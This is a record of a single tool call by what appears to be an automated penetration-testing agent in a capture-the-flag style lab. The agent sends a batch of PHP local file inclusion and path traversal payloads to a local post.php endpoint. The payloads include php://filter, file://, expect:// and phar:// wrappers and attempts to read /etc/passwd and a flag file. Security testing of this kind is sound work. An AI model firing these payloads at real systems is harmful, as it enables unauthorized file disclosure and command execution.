# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, testing PHP stream wrappers that can be resolved BEFORE the posts/ prefix is appended, including php://filter with resource pointing to existing files, and file_exists behavior with various wrappers","directly_call_identifier":"stream_wrapper_file_exists_interaction_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32798","concurrent":10,"delay-seconds":0,"https":"no","max-body-size":512,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_mKTH|\u003e\n/post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=php://filter/resource=EternalBlue\n/post.php?id=php://filter/convert.base64-encode/resource=../flag\n/post.php?id=php://filter/convert.base64-encode/resource=/etc/passwd\n/post.php?id=file:///etc/passwd\n/post.php?id=file:///var/www/html/posts/EternalBlue.php\n/post.php?id=/etc/passwd\n/post.php?id=./../../etc/passwd\n/post.php?id=php://stdin\n/post.php?id=php://memory\n/post.php?id=php://temp\n/post.php?id=zip://php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=phar://EternalBlue\n/post.php?id=data://text/plain,hello\n/post.php?id=expect://id\n/post.php?id=ssh2.exec:echo+hello\n/post.php?id=ogg://audio_event\n/post.php?id=netdoc:///etc/passwd\n\u003c|TOOL_PARAM_paths_END_mKTH|\u003e","redirect-times":0,"timeout":10}}
```

